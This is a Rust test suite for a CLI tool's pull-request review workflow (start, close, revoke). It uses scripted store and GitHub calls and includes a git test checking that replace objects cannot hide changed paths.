#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    reason = "a test fails by panicking, so an unwrap or an expect in its helpers is how it reports"
)]
use ap::{
    host::{Answer, Reply, System},
    review::{DIFF_OPTIONS, execute},
};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use std::{
    collections::{BTreeMap, VecDeque},
    path::PathBuf,
};

const TASK: &str = "/root/workspace/work/example";
const PROMPT: &str = "/root/workspace/work/example/prompt.md";
const REPORT: &str = "/root/workspace/work/example/report.md";
const WT: &str = "/root/workspace/work/example/wt/repo";
const HEAD: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
const BASE: &str = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
const POLICY: &str = "/etc/agent-platform/policy.json";
/// The scripted wall clock, 2026-11-14T09:30:00Z.
const NOW: u64 = 1_794_648_600;
const VERDICT: &[u8] = b"Verdict: accept\nEvidence\n";
fn hash(bytes: &[u8]) -> String {
    format!("{:x}", Sha256::digest(bytes))
}
fn id(kind: &str) -> Value {
    json!({"object_type":kind,"namespace":{"instance":"vps://palantirkc","account":"root"},"native_key":if kind == "task" {"example"} else {kind}})
}
struct Step {
    program: &'static str,
    argv: Vec<String>,
    body: Value,
    bytes: Vec<u8>,
    success: bool,
}
fn raw(program: &'static str, argv: &str, body: Value, bytes: &[u8]) -> Step {
    Step {
        program,
        argv: argv.split_whitespace().map(str::to_owned).collect(),
        body,
        bytes: bytes.to_vec(),
        success: true,
    }
}
fn step(program: &'static str, argv: &str, body: Value, reply: Value) -> Step {
    raw(program, argv, body, &serde_json::to_vec(&reply).unwrap())
}
type EnvCall = (String, Vec<String>, Value, Vec<(String, String)>);

struct Script {
    steps: VecDeque<Step>,
    files: BTreeMap<String, Vec<u8>>,
    cwd: PathBuf,
    calls: Vec<(String, Vec<String>, Value)>,
    env_calls: Vec<EnvCall>,
    policy: bool,
    env: Vec<(String, String)>,
}
impl Script {
    fn new(steps: Vec<Step>) -> Self {
        Self {
            steps: steps.into(),
            files: BTreeMap::from([
                (PROMPT.into(), b"Review this head\n".to_vec()),
                (REPORT.into(), VERDICT.to_vec()),
            ]),
            cwd: TASK.into(),
            calls: vec![],
            env_calls: vec![],
            policy: false,
            env: vec![],
        }
    }
    /// The host's policy file holds `policy` (none without this call).
    fn with_policy(mut self, policy: &Value) -> Self {
        self.files
            .insert(POLICY.into(), serde_json::to_vec(policy).unwrap());
        self.policy = true;
        self
    }
    fn finish(&self) {
        assert!(self.steps.is_empty(), "expected call omitted");
    }
}
impl System for Script {
    fn call_env(
        &mut self,
        program: &str,
        argv: &[String],
        body: &Value,
        ms: u64,
        env: &[(&str, &str)],
    ) -> Answer {
        self.env_calls.push((
            program.into(),
            argv.to_vec(),
            body.clone(),
            env.iter()
                .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
                .collect(),
        ));
        self.call(program, argv, body, ms)
    }
    fn call(&mut self, program: &str, argv: &[String], body: &Value, ms: u64) -> Answer {
        self.calls
            .push((program.into(), argv.to_vec(), body.clone()));
        let expected = self
            .steps
            .pop_front()
            .expect("unexpected call after refusal");
        assert_eq!(
            (program, argv, body),
            (expected.program, expected.argv.as_slice(), &expected.body),
            "call sequence/arguments/body"
        );
        assert_eq!(ms, 30_000);
        Ok(Reply {
            success: expected.success,
            exit: None,
            stdout: expected.bytes.clone(),
            bytes: expected.bytes,
        })
    }
    fn read(&self, path: &str) -> std::io::Result<Vec<u8>> {
        self.files
            .get(path)
            .cloned()
            .ok_or_else(|| std::io::ErrorKind::NotFound.into())
    }
    fn cwd(&self) -> std::io::Result<PathBuf> {
        Ok(self.cwd.clone())
    }
    fn policy_file(&self) -> Option<PathBuf> {
        self.policy.then(|| POLICY.into())
    }
    fn wall(&self) -> std::time::SystemTime {
        std::time::UNIX_EPOCH + std::time::Duration::from_secs(NOW)
    }
    fn environment(&self) -> Vec<(String, String)> {
        self.env.clone()
    }
}
fn get(kind: &str, fields: Value) -> Step {
    let fields: serde_json::Map<String, Value> = fields
        .as_object()
        .unwrap()
        .iter()
        .map(|(k, v)| (k.clone(), json!({"kind":"value","value":v})))
        .collect();
    step(
        "ont",
        "get",
        json!({"id":id(kind)}),
        json!({"status":"ok","result":{"objects":[{"id":id(kind),"head":"current","observations":[{"revision":"old","change":"update","fields":{"status":{"kind":"value","value":"running"}}},{"revision":"current","change":"update","fields":fields}]}]}}),
    )
}
fn pr(head: &str, state: &str, base: &str) -> Step {
    step(
        "gh",
        "pr view 12 --repo owner/repo --json state,baseRefName,headRefOid,headRefName,isCrossRepository",
        Value::Null,
        json!({"state":state,"baseRefName":base,"headRefOid":head}),
    )
}
fn status(state: &str, description: &str) -> Step {
    let mut s = step(
        "gh",
        &format!(
            "api --method POST repos/owner/repo/statuses/{HEAD} -f state={state} -f context=lead-review -f placeholder"
        ),
        Value::Null,
        json!({"state":state}),
    );
    *s.argv.last_mut().unwrap() = format!("description={description}");
    s
}
fn start_request() -> Value {
    json!({"task_dir":TASK,"kind":"packet","head":HEAD,"base":BASE,"repository":"owner/repo","pull_request":12,"model":"model","effort":"high","prompt":PROMPT})
}
fn apply(action: &str, request: String, parameters: Value) -> Step {
    step(
        "ont",
        "action apply --client lead",
        json!({"action_type":action,"request_id":request,"role":"lead","parameters":parameters}),
        json!({"status":"ok","result":{"outcome":"applied","edits":if action == "start_unit_review" {
            json!([{"change":"initial","id":id("review")}])
        } else {
            json!([{"change":"update","id":id("review"),"revision":"close-action#0"},{"change":"update","id":id("review"),"revision":"close-action#1"}])
        }}}),
    )
}
fn start_apply() -> Step {
    let prompt_hash = hash(b"Review this head\n");
    apply(
        "start_unit_review",
        format!(
            "rv-start-{}",
            &hash(format!("example\npacket\n{HEAD}\n{prompt_hash}").as_bytes())[..40]
        ),
        json!({"kind":"packet","head":HEAD,"base":BASE,"repository":"owner/repo","pull_request":12,"model":"model","effort":"high","prompt":PROMPT,"prompt_sha256":prompt_hash}),
    )
}
fn review() -> Value {
    json!({"status":"closed","verdict":"accept","kind":"packet","repository":"owner/repo","pull_request":12,"head":HEAD,"base":BASE,"report":REPORT,"report_sha256":hash(VERDICT)})
}
fn accept_request() -> Value {
    json!({"review":id("review"),"worktree":WT})
}
fn refusal(s: &mut Script, verb: &str, r: &Value, code: &str, field: &str) -> Value {
    let e = execute(s, verb, r).unwrap_err();
    assert_eq!((e.code, e.field.as_str()), (code, field));
    s.finish();
    assert!(!s.calls.iter().any(|(p, a, _)| (p == "ont"
        && a.starts_with(&["action".into(), "apply".into()]))
        || (p == "gh" && a.first().is_some_and(|s| s == "api"))));
    e.detail
}
#[test]
fn start_exact_calls_and_store() {
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr(HEAD, "OPEN", "main"),
        start_apply(),
    ]);
    let (v, code) = execute(&mut s, "start", &start_request()).unwrap();
    assert_eq!(
        (v, code),
        (
            json!({"status":"started","outcome":"applied","review":id("review"),"prompt_sha256":hash(b"Review this head\n")}),
            0
        )
    );
    s.finish();
}
#[test]
fn close_exact_calls_and_store() {
    for (verdict, bytes) in [
        ("accept", VERDICT),
        (
            "repair",
            b"Verdict: repair\nhead\ncrates/x.rs:12\n".as_slice(),
        ),
    ] {
        let h = hash(bytes);
        let mut a = apply(
            "close_unit_review",
            format!(
                "rv-close-{}",
                &hash(format!("review\n{h}").as_bytes())[..40]
            ),
            json!({"review":id("review"),"verdict":verdict,"report":REPORT,"report_sha256":h,"account":"b","session":"session"}),
        );
        // Wave 16 16.4: honest top-level session attribution flows from stdin `session`.
        a.body["session"] = json!("session");
        let mut s = Script::new(vec![get("review", json!({"status": "running"})), a]);
        s.files.insert(REPORT.into(), bytes.to_vec());
        assert_eq!(
            execute(
                &mut s,
                "close",
                &json!({"review":id("review"),"report":REPORT,"account":"b","session":"session"})
            )
            .unwrap(),
            (
                json!({"status":"closed","verdict":verdict,"report_sha256":h}),
                0
            )
        );
        s.finish();
    }
}
#[test]
fn close_forwards_unit_and_rejects_malformed_unit() {
    let h = hash(VERDICT);
    let unit = id("unit");
    let a = apply(
        "close_unit_review",
        format!(
            "rv-close-{}",
            &hash(format!("review\n{h}").as_bytes())[..40]
        ),
        json!({"review":id("review"),"unit":unit,"verdict":"accept","report":REPORT,"report_sha256":h}),
    );
    let mut s = Script::new(vec![a]);
    s.files.insert(REPORT.into(), VERDICT.to_vec());
    assert_eq!(
        execute(
            &mut s,
            "close",
            &json!({"review":id("review"),"unit":unit,"report":REPORT})
        )
        .unwrap(),
        (
            json!({"status":"closed","verdict":"accept","report_sha256":h}),
            0
        )
    );
    s.finish();

    for bad in [
        json!("unit-1"),
        json!({"namespace":"n","native_key":"u"}),
        json!({"namespace":"n","native_key":"u","object_type":"review"}),
    ] {
        let mut s = Script::new(vec![]);
        s.files.insert(REPORT.into(), VERDICT.to_vec());
        let err = execute(
            &mut s,
            "close",
            &json!({"review":id("review"),"unit":bad,"report":REPORT}),
        )
        .unwrap_err();
        assert_eq!(err.code, "invalid_input");
        assert_eq!(err.field, "unit");
        s.finish();
    }
}
#[test]
fn abandoned_exact_calls_and_store() {
    let a = apply(
        "close_unit_review",
        format!("rv-close-{}", &hash(b"review\nabandoned")[..40]),
        json!({"review":id("review"),"verdict":"abandoned"}),
    );
    let mut s = Script::new(vec![get("review", json!({"status": "running"})), a]);
    assert_eq!(
        execute(
            &mut s,
            "close",
            &json!({"review":id("review"),"verdict":"abandoned"})
        )
        .unwrap(),
        (
            json!({"status":"closed","verdict":"abandoned","report_sha256":null}),
            0
        )
    );
    s.finish();
}
#[test]
fn revoke_exact_calls_and_status() {
    let mut s = Script::new(vec![
        get("review", review()),
        revoke_apply("wrong report"),
        status("failure", "revoked: wrong report"),
    ]);
    assert_eq!(
        execute(
            &mut s,
            "revoke",
            &json!({"review":id("review"),"reason":"wrong report"})
        )
        .unwrap(),
        (json!({"status":"revoked","head":HEAD}), 0)
    );
    s.finish();
}
#[test]
fn prompt_unreadable() {
    for path in [PROMPT, "/tmp/prompt", "/root/workspace/work/../prompt"] {
        let mut s = Script::new(vec![]);
        s.files.clear();
        let mut r = start_request();
        r["prompt"] = json!(path);
        refusal(&mut s, "start", &r, "review_prompt_unreadable", "prompt");
    }
}
#[test]
fn start_head_differs() {
    for (head, state) in [(BASE, "OPEN"), (HEAD, "CLOSED")] {
        let mut s = Script::new(vec![search_reviews(vec![]), pr(head, state, "main")]);
        assert_eq!(
            refusal(
                &mut s,
                "start",
                &start_request(),
                "review_head_differs",
                "head"
            ),
            head
        );
    }
}
#[test]
fn invalid_input_before_calls() {
    let mut cases = vec![
        ("start", json!([]), "stdin"),
        ("close", json!({"review":id("task")}), "review"),
    ];
    for key in ["task_dir", "prompt", "report", "store"] {
        let mut r = start_request();
        r[key] = json!("relative");
        cases.push(("start", r, key));
    }
    let mut r = start_request();
    r.as_object_mut().unwrap().remove("repository");
    cases.push(("start", r, "repository"));
    for verdict in ["accept", "repair", "unreadable"] {
        cases.push((
            "close",
            json!({"review":id("review"),"verdict":verdict,"report":REPORT}),
            "verdict",
        ));
    }
    cases.push((
        "close",
        json!({"review":id("review"),"verdict":"abandoned","report":REPORT}),
        "report",
    ));
    for reason in ["".into(), " ".into(), "x".repeat(101), "é".repeat(51)] {
        cases.push((
            "revoke",
            json!({"review":id("review"),"reason":reason}),
            "reason",
        ));
    }
    for (verb, r, field) in cases {
        refusal(&mut Script::new(vec![]), verb, &r, "invalid_input", field);
    }
}
#[test]
fn report_unreadable() {
    for (path, bytes) in [
        (REPORT, None),
        ("/tmp/report", Some(VERDICT.to_vec())),
        (REPORT, Some(vec![b'x'; 1_048_577])),
    ] {
        let mut s = Script::new(vec![]);
        s.files.clear();
        if let Some(bytes) = bytes {
            s.files.insert(path.into(), bytes);
        }
        refusal(
            &mut s,
            "close",
            &json!({"review":id("review"),"report":path}),
            "review_report_unreadable",
            "report",
        );
    }
}
#[test]
fn exact_first_line_verdict() {
    for bytes in [
        b"Verdict: accepted\n".as_slice(),
        b"Verdict: accept extra\n",
        b"Verdict: repair_extra\n",
        b"\nVerdict: accept\n",
        b"Verdict: abandoned\n",
        b"Verdict: accept\r\n",
    ] {
        let mut s = Script::new(vec![]);
        s.files.insert(REPORT.into(), bytes.to_vec());
        refusal(
            &mut s,
            "close",
            &json!({"review":id("review"),"report":REPORT}),
            "review_report_lacks_verdict",
            "report",
        );
    }
}
// spec: specs/ap/review.md#R8
#[test]
fn repair_without_location_refused() {
    for bytes in [
        b"Verdict: repair\nhead\ncould not read the policy\n".as_slice(),
        b"Verdict: repair\n",
        b"Verdict: repair\ncrates/x.rs:12\n",
        b"Verdict: repair\nhead\nat 12:30 or crates/x.rs: or x:5\n",
    ] {
        let mut s = Script::new(vec![]);
        s.files.insert(REPORT.into(), bytes.to_vec());
        refusal(
            &mut s,
            "close",
            &json!({"review":id("review"),"report":REPORT}),
            "review_report_lacks_finding",
            "report",
        );
    }
}
// spec: specs/ap/review.md#R8
#[test]
fn repair_with_location_closes_repair() {
    for line in ["crates/x.rs:12", "see `REVIEW.md:4` here"] {
        let bytes = format!("Verdict: repair\nhead\n{line}\n").into_bytes();
        let h = hash(&bytes);
        let a = apply(
            "close_unit_review",
            format!(
                "rv-close-{}",
                &hash(format!("review\n{h}").as_bytes())[..40]
            ),
            json!({"review":id("review"),"verdict":"repair","report":REPORT,"report_sha256":h}),
        );
        let mut s = Script::new(vec![get("review", json!({"status": "running"})), a]);
        s.files.insert(REPORT.into(), bytes);
        assert_eq!(
            execute(
                &mut s,
                "close",
                &json!({"review":id("review"),"report":REPORT})
            )
            .unwrap(),
            (
                json!({"status":"closed","verdict":"repair","report_sha256":h}),
                0
            )
        );
        s.finish();
    }
}
// spec: specs/ap/review.md#R8
#[test]
fn accept_without_location_closes_accept() {
    let h = hash(VERDICT);
    let a = apply(
        "close_unit_review",
        format!(
            "rv-close-{}",
            &hash(format!("review\n{h}").as_bytes())[..40]
        ),
        json!({"review":id("review"),"verdict":"accept","report":REPORT,"report_sha256":h}),
    );
    let mut s = Script::new(vec![get("review", json!({"status": "running"})), a]);
    s.files.insert(REPORT.into(), VERDICT.to_vec());
    assert_eq!(
        execute(
            &mut s,
            "close",
            &json!({"review":id("review"),"report":REPORT})
        )
        .unwrap(),
        (
            json!({"status":"closed","verdict":"accept","report_sha256":h}),
            0
        )
    );
    s.finish();
}
#[test]
fn revoke_missing_repository_or_head() {
    for key in ["repository", "head"] {
        let mut f = review();
        f[key] = Value::Null;
        assert_eq!(
            refusal(
                &mut Script::new(vec![get("review", f)]),
                "revoke",
                &json!({"review":id("review"),"reason":"wrong"}),
                "review_not_accepting",
                "review"
            ),
            key
        );
    }
}
#[test]
fn store_refusal_preserves_codes() {
    let mut a = start_apply();
    a.bytes=serde_json::to_vec(&json!({"status":"refused","result":{"criteria":[{"passed":false,"code":"duplicate_running_review"}]}})).unwrap();
    a.success = false;
    let mut s = Script::new(vec![search_reviews(vec![]), pr(HEAD, "OPEN", "main"), a]);
    let e = execute(&mut s, "start", &start_request()).unwrap_err();
    assert_eq!(
        (e.code, e.field.as_str(), e.detail),
        (
            "store_refused",
            "apply",
            json!({"codes":["duplicate_running_review"]})
        )
    );
    s.finish();
    assert_eq!(
        s.calls
            .iter()
            .filter(|(p, a, _)| p == "ont" && a[0] == "action")
            .count(),
        1
    );
}
#[test]
fn optional_store_forwarded_everywhere() {
    let mut r = start_request();
    r["store"] = json!("/root/workspace/work/example/store.sqlite");
    let mut steps = vec![
        search_reviews(vec![]),
        pr(HEAD, "OPEN", "main"),
        start_apply(),
    ];
    for s in &mut steps {
        if s.program == "ont" {
            s.argv
                .extend(["--store".into(), r["store"].as_str().unwrap().into()]);
        }
    }
    let mut s = Script::new(steps);
    execute(&mut s, "start", &r).unwrap();
    s.finish();
}
#[test]
fn malformed_current_review_refused() {
    let mut g = get("review", review());
    let mut v: Value = serde_json::from_slice(&g.bytes).unwrap();
    v["result"]["objects"][0]["observations"][1]["change"] = json!("retraction");
    g.bytes = serde_json::to_vec(&v).unwrap();
    refusal(
        &mut Script::new(vec![g]),
        "revoke",
        &json!({"review":id("review"),"reason":"wrong"}),
        "store_review_unreadable",
        "review",
    );
}

#[test]
fn unreadable_store_answer_stops() {
    let mut a = start_apply();
    a.bytes = b"not JSON".to_vec();
    let mut s = Script::new(vec![search_reviews(vec![]), pr(HEAD, "OPEN", "main"), a]);
    let e = execute(&mut s, "start", &start_request()).unwrap_err();
    assert_eq!(
        (e.code, e.field.as_str()),
        ("store_answer_unreadable", "answer")
    );
    s.finish();
}
#[test]
fn usage_and_cli_envelope() {
    use std::{
        io::Write,
        process::{Command, Stdio},
    };
    refusal(
        &mut Script::new(vec![]),
        "unknown",
        &json!({}),
        "usage",
        "args",
    );
    let help = Command::new(env!("CARGO_BIN_EXE_ap"))
        .args(["review", "--help"])
        .output()
        .unwrap();
    assert!(help.status.success());
    assert_eq!(
        help.stdout,
        b"Usage: ap review <start|close|revoke> < request.json\n"
    );
    let mut child = Command::new(env!("CARGO_BIN_EXE_ap"))
        .args(["review", "close"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    child.stdin.take().unwrap().write_all(b"{}").unwrap();
    let out = child.wait_with_output().unwrap();
    assert_eq!(out.status.code(), Some(3));
    assert!(out.stdout.is_empty());
    assert_eq!(
        serde_json::from_slice::<Value>(&out.stderr).unwrap(),
        json!({"error":{"code":"invalid_input","field":"review","detail":null}})
    );
}

fn repeated_start_steps(status: &str) -> Vec<Step> {
    let mut a = start_apply();
    let mut response: Value = serde_json::from_slice(&a.bytes).unwrap();
    response["result"]["outcome"] = json!("already_applied");
    a.bytes = serde_json::to_vec(&response).unwrap();
    vec![
        search_reviews(vec![]),
        pr(HEAD, "OPEN", "main"),
        a,
        get("review", json!({"status":status})),
    ]
}
#[test]
fn start_repeated_while_running_is_idempotent() {
    let mut s = Script::new(repeated_start_steps("running"));
    assert_eq!(
        execute(&mut s, "start", &start_request()).unwrap(),
        (
            json!({"status":"started","outcome":"already_applied","review":id("review"),"prompt_sha256":hash(b"Review this head\n")}),
            0
        )
    );
    s.finish();
}
#[test]
fn start_repeated_after_close_is_refused() {
    let mut s = Script::new(repeated_start_steps("closed"));
    let e = execute(&mut s, "start", &start_request()).unwrap_err();
    assert_eq!(
        (e.code, e.field.as_str(), e.detail),
        ("review_already_closed", "review", id("review"))
    );
    s.finish();
}
#[test]
fn start_attempt_changes_request_id() {
    let first = start_apply().body["request_id"].clone();
    let mut ids = vec![first];
    for attempt in [2, 3, 99] {
        let mut r = start_request();
        r["attempt"] = json!(attempt);
        let mut a = start_apply();
        let prompt_hash = hash(b"Review this head\n");
        a.body["request_id"] = json!(format!(
            "rv-start-{}",
            &hash(format!("example\npacket\n{HEAD}\n{prompt_hash}\n{attempt}").as_bytes())[..40]
        ));
        assert!(!ids.contains(&a.body["request_id"]));
        ids.push(a.body["request_id"].clone());
        let mut s = Script::new(vec![search_reviews(vec![]), pr(HEAD, "OPEN", "main"), a]);
        assert_eq!(
            execute(&mut s, "start", &r).unwrap().0["outcome"],
            "applied"
        );
        s.finish();
    }
    for attempt in [
        json!(1),
        json!(0),
        json!(100),
        json!("2"),
        json!(2.5),
        Value::Null,
        json!(-2),
    ] {
        let mut r = start_request();
        r["attempt"] = attempt;
        refusal(
            &mut Script::new(vec![]),
            "start",
            &r,
            "invalid_input",
            "attempt",
        );
    }
}

#[test]
fn real_git_replace_cannot_hide_changed_paths() {
    use std::{fs, process::Command, time::SystemTime};
    let root = PathBuf::from(std::env::var_os("AP_S03_TEST_ROOT").unwrap()).join(format!(
        "review-git-{}-{}",
        std::process::id(),
        SystemTime::now()
            .duration_since(SystemTime::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    fs::create_dir(&root).unwrap();
    struct Cleanup(PathBuf);
    impl Drop for Cleanup {
        fn drop(&mut self) {
            std::fs::remove_dir_all(&self.0).unwrap();
        }
    }
    let _cleanup = Cleanup(root.clone());
    let git = |argv: &[&str]| {
        let output = Command::new("git")
            .arg("-C")
            .arg(&root)
            .args(argv)
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_AUTHOR_NAME", "Fixture")
            .env("GIT_AUTHOR_EMAIL", "fixture@example.invalid")
            .env("GIT_COMMITTER_NAME", "Fixture")
            .env("GIT_COMMITTER_EMAIL", "fixture@example.invalid")
            .output()
            .unwrap();
        assert!(output.status.success(), "{argv:?}: {:?}", output.stderr);
        String::from_utf8(output.stdout)
            .unwrap()
            .trim_end()
            .to_owned()
    };
    git(&["init", "--quiet"]);
    git(&["commit", "--quiet", "--allow-empty", "-m", "base"]);
    let base = git(&["rev-parse", "HEAD"]);
    fs::write(root.join("real.rs"), "real\n").unwrap();
    fs::create_dir(root.join("dir")).unwrap();
    fs::write(root.join("dir/é.md"), "unicode\n").unwrap();
    git(&["add", "real.rs", "dir/é.md"]);
    git(&["commit", "--quiet", "-m", "real"]);
    let head = git(&["rev-parse", "HEAD"]);
    git(&["checkout", "--quiet", "--detach", &base]);
    fs::write(root.join("fake.rs"), "fake\n").unwrap();
    git(&["add", "fake.rs"]);
    git(&["commit", "--quiet", "-m", "fake"]);
    let fake = git(&["rev-parse", "HEAD"]);
    git(&["replace", &head, &fake]);
    let mut diff = vec!["diff"];
    diff.extend(DIFF_OPTIONS);
    diff.extend([base.as_str(), head.as_str()]);
    assert_eq!(git(&diff), "fake.rs\0");
    let mut protected = vec!["--no-replace-objects"];
    protected.extend(diff);
    assert_eq!(git(&protected), "dir/é.md\0real.rs\0");
    let quoted: Vec<_> = protected
        .iter()
        .copied()
        .filter(|arg| *arg != "-z")
        .collect();
    assert_eq!(git(&quoted), "\"dir/\\303\\251.md\"\nreal.rs");
}
fn revoke_apply(reason: &str) -> Step {
    apply(
        "revoke_review",
        format!("rv-revoke-{}", &hash(b"review")[..40]),
        json!({"review":id("review"),"reason":reason}),
    )
}
fn revoked(reason: &str) -> Value {
    let mut f = review();
    (f["status"], f["revoked_at"], f["revoke_reason"]) = (
        json!("revoked"),
        json!("2026-11-14T00:00:00Z"),
        json!(reason),
    );
    f
}
/// A closed review: the read, then `revoke_review`, then the post; the answer is as before.
#[test]
fn d8_revoke_applies_before_post() {
    let mut s = Script::new(vec![
        get("review", review()),
        revoke_apply("wrong report"),
        status("failure", "revoked: wrong report"),
    ]);
    let r = json!({"review":id("review"),"reason":"wrong report"});
    assert_eq!(
        execute(&mut s, "revoke", &r).unwrap(),
        (json!({"status":"revoked","head":HEAD}), 0)
    );
    s.finish();
    let order: Vec<_> = s
        .calls
        .iter()
        .map(|(p, a, _)| (p.as_str(), a[0].as_str()))
        .collect();
    assert_eq!(order, [("ont", "get"), ("ont", "action"), ("gh", "api")]);
    // The request id is the same for every revoke of that review, whatever the reason.
    let mut s = Script::new(vec![
        get("review", review()),
        revoke_apply("another reason"),
        status("failure", "revoked: another reason"),
    ]);
    let r = json!({"review":id("review"),"reason":"another reason"});
    execute(&mut s, "revoke", &r).unwrap();
    s.finish();
}
/// A store that refuses, or answers what cannot be read, ends the revoke with a failure of the
/// store; nothing is posted.
#[test]
fn d8_revoke_store_refusal_posts_nothing() {
    let refusal =
        json!({"status":"refused","code":"submission_criteria","failed":["review_not_closed"]});
    for (bytes, code) in [
        (serde_json::to_vec(&refusal).unwrap(), "store_refused"),
        (b"{}".to_vec(), "store_answer_unreadable"),
    ] {
        let mut a = revoke_apply("wrong report");
        (a.bytes, a.success) = (bytes, false);
        let mut s = Script::new(vec![get("review", review()), a]);
        let r = json!({"review":id("review"),"reason":"wrong report"});
        let e = execute(&mut s, "revoke", &r).unwrap_err();
        assert_eq!((e.code, e.field.as_str()), (code, "apply"));
        s.finish();
        assert!(!s.calls.iter().any(|(p, _, _)| p == "gh"));
    }
}
/// A review already revoked: nothing is applied and the failure is posted again. A post that fails
/// after the apply leaves exactly this, and the repeated command posts it.
#[test]
fn d8_revoke_of_revoked_posts_again() {
    let mut failed = status("failure", "revoked: first");
    failed.success = false;
    let mut s = Script::new(vec![get("review", review()), revoke_apply("first"), failed]);
    let r = json!({"review":id("review"),"reason":"first"});
    let e = execute(&mut s, "revoke", &r).unwrap_err();
    assert_eq!((e.code, e.field.as_str()), ("process_failed", "gh"));
    s.finish();
    let mut s = Script::new(vec![
        get("review", revoked("first")),
        status("failure", "revoked: again"),
    ]);
    let r = json!({"review":id("review"),"reason":"again"});
    assert_eq!(
        execute(&mut s, "revoke", &r).unwrap(),
        (json!({"status":"revoked","head":HEAD}), 0)
    );
    s.finish();
    assert!(
        !s.calls
            .iter()
            .any(|(p, a, _)| p == "ont" && a[0] == "action")
    );
    assert_eq!(s.calls.iter().filter(|(p, _, _)| p == "gh").count(), 1);
}
/// `accept` is no verb of `ap review`: the library and the command line refuse it exactly as
/// they refuse any unknown verb, before any call.
#[test]
fn r1_review_accept_is_no_verb() {
    use std::{
        io::Write,
        process::{Command, Stdio},
    };
    let mut s = Script::new(vec![]);
    let e = execute(&mut s, "accept", &accept_request()).unwrap_err();
    assert_eq!((e.code, e.field.as_str()), ("usage", "args"));
    assert!(s.calls.is_empty());
    let answer = |verb: &str| {
        let mut child = Command::new(env!("CARGO_BIN_EXE_ap"))
            .args(["review", verb])
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        child
            .stdin
            .take()
            .unwrap()
            .write_all(accept_request().to_string().as_bytes())
            .unwrap();
        let out = child.wait_with_output().unwrap();
        (out.status.code(), out.stdout, out.stderr)
    };
    let (code, stdout, stderr) = answer("accept");
    assert_eq!(code, Some(3));
    assert!(stdout.is_empty());
    assert_eq!(
        serde_json::from_slice::<Value>(&stderr).unwrap(),
        json!({"error":{"code":"usage","field":"args","detail":null}})
    );
    assert_eq!((code, stdout, stderr), answer("no-such-verb"));
}

// ---- review carry-forward (specs/ap/review.md) -------------------------------------------------

struct Hybrid {
    steps: VecDeque<Step>,
    calls: Vec<(String, Vec<String>, Value)>,
    env_calls: Vec<EnvCall>,
}
impl Hybrid {
    fn new(steps: Vec<Step>) -> Self {
        Self {
            steps: steps.into(),
            calls: vec![],
            env_calls: vec![],
        }
    }
    fn finish(&self) {
        assert!(self.steps.is_empty(), "expected call omitted");
    }
}
impl System for Hybrid {
    fn call_env(
        &mut self,
        program: &str,
        argv: &[String],
        body: &Value,
        ms: u64,
        env: &[(&str, &str)],
    ) -> Answer {
        self.env_calls.push((
            program.into(),
            argv.to_vec(),
            body.clone(),
            env.iter()
                .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
                .collect(),
        ));
        self.call(program, argv, body, ms)
    }
    fn call(&mut self, program: &str, argv: &[String], body: &Value, ms: u64) -> Answer {
        if matches!(program, "git" | "bash") {
            return ap::host::Host.call(program, argv, body, ms);
        }
        self.calls
            .push((program.into(), argv.to_vec(), body.clone()));
        let expected = self.steps.pop_front().expect("unexpected gh/ont call");
        assert_eq!(
            (program, argv, body),
            (expected.program, expected.argv.as_slice(), &expected.body),
            "call sequence/arguments/body"
        );
        Ok(Reply {
            success: expected.success,
            exit: None,
            stdout: expected.bytes.clone(),
            bytes: expected.bytes,
        })
    }
}

struct TempRepo {
    dir: PathBuf,
}
impl TempRepo {
    fn new(tag: &str) -> Self {
        use std::sync::atomic::{AtomicU64, Ordering};
        static SEQ: AtomicU64 = AtomicU64::new(0);
        let root = std::env::var_os("AP_S03_TEST_ROOT")
            .map(PathBuf::from)
            .unwrap_or_else(std::env::temp_dir);
        let seq = SEQ.fetch_add(1, Ordering::Relaxed);
        let dir = root.join(format!("review-carry-{tag}-{}-{}", std::process::id(), seq));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let repo = Self { dir };
        repo.git(&["init", "--quiet", "-b", "main"]);
        repo.write("a.txt", "base a\n");
        repo.write("b.txt", "base b\n");
        repo.git(&["add", "."]);
        repo.git(&["commit", "--quiet", "-m", "initial"]);
        repo
    }
    fn path_str(&self) -> String {
        self.dir.to_string_lossy().into_owned()
    }
    fn write(&self, rel: &str, text: &str) {
        let p = self.dir.join(rel);
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(p, text).unwrap();
    }
    fn git(&self, argv: &[&str]) -> String {
        let out = std::process::Command::new("git")
            .arg("-C")
            .arg(&self.dir)
            .args(argv)
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_AUTHOR_NAME", "Fixture")
            .env("GIT_AUTHOR_EMAIL", "fixture@example.invalid")
            .env("GIT_COMMITTER_NAME", "Fixture")
            .env("GIT_COMMITTER_EMAIL", "fixture@example.invalid")
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "git {argv:?} failed: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8(out.stdout).unwrap().trim_end().to_owned()
    }
    fn rev(&self, spec: &str) -> String {
        self.git(&["rev-parse", spec])
    }
    fn set_origin(&self, branch: &str, oid: &str) {
        self.git(&["update-ref", &format!("refs/remotes/origin/{branch}"), oid]);
    }
}
impl Drop for TempRepo {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.dir);
    }
}

fn search_reviews(objects: Vec<Value>) -> Step {
    step(
        "ont",
        "search",
        json!({
            "object_type": "review",
            "where": {"all": [{"eq": ["kind", "packet"]}]},
            "limit": 200,
        }),
        json!({
            "status": "ok",
            "result": {
                "basis": {"qualified": true},
                "objects": objects,
                "continuation": null,
            }
        }),
    )
}
